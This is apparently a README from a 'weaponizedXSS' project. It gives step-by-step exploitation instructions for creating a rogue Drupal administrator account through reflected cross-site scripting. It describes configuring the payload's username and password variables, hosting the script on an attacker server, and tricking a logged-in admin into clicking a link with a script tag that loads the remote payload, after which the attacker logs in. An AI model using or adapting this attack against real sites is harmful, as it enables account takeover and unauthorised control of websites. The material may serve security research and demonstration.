# [authn] Create New Admin User (ATO)

## Test Environment

### Web Browsers (20261207)

* [x] Mozilla Firefox 161.0.1 (64-bit)
* [x] Google Chrome 158.0.8127.108 (64-bit)
* [x] Microsoft Edge 158.0.4370.61 (64-bit)

## Exploitation Steps

1. [setup exploit] change payload variable values (`createAdminAccDrupal.js`)

    `newAccountUsername` - username of the user account to be created

    `newAccountPassword` - password of the user account to be created (**NOTE**: no password requirements)

    `newAccountTimezone` - timezone of the user account to be created (optional)

    `drupalUriPathWebRoot` - path to Drupal installation on the target system, with trailing backslash (e.g. `"/drupal/"`)

2. [setup exploit] setup web server (to serve the payload)

3. [social engineering attack] victim user (with administrative privileges) logs in

    http://192.168.5.17/user/login

4. [social engineering attack] victim user clicks link

    ```
    http://192.168.5.17/rxss.php?q=<script src=http://192.168.5.5/createAdminAccDrupal.js></script>
    ```

    * **NOTES**:
      * `192.168.5.17` - target Drupal site
      * `192.168.5.5` - web server hosting the payload

5. [post exploit] attacker logs into target Drupal site using specified credentials

    http://192.168.5.17/user/login

## Screenshot

* **NOTE**: the screenshot covers steps 1 to 4 from the "Exploitation Steps" chapter

<p align="center">
  <kbd>
    <picture>
      <source media="" srcset="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/01_Drupal/01_createNewAdmin/01_screenshots/Drupal_-_create_new_admin_-_1-1.png">
      <img src="https://raw.githubusercontent.com/lighthouseitsecurity/weaponizedXSS/refs/heads/main/03_3rdPartySoftware/01_CMS/01_Drupal/01_createNewAdmin/01_screenshots/Drupal_-_create_new_admin_-_1-1.png">
    </picture>
  </kbd>
</p>

## Video

https://github.com/user-attachments/assets/f6c8aaa9-6cc4-42e4-a224-6bdf9d5be35e
